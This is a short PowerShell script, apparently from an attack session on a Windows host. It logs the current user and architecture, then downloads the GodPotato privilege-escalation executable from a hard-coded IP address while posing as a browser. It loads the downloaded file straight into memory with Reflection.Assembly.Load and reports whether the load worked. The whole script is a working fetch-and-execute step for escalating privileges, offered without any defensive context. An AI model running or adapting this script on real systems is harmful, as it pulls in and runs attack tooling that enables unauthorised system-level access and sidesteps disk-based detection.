$o = @()
$o += "BITS=" + [IntPtr]::Size
$o += "USER=" + [Security.Principal.WindowsIdentity]::GetCurrent().Name
$wc = New-Object Net.WebClient
$wc.Headers.Add("User-Agent","Mozilla/5.0")
try {
  $b = $wc.DownloadData("http://89.117.1.18:8088/GodPotato-NET4.exe")
  $sha = [BitConverter]::ToString(([Security.Cryptography.SHA256]::Create()).ComputeHash($b)) -replace '-',''
  $o += "len=" + $b.Length + " sha=" + $sha
  $o += "first8=" + [BitConverter]::ToString($b[0..7])
  try { $a = [Reflection.Assembly]::Load($b); $o += "LOAD OK " + $a.FullName } catch { $o += "LOAD FAIL " + $_.Exception.Message }
} catch { $o += "DL ERR " + $_.Exception.Message }
try { $o += "PSVER=" + $PSVersionTable.PSVersion.ToString() + " CLR=" + [System.Environment]::Version.ToString() } catch {}
$o -join "`n"
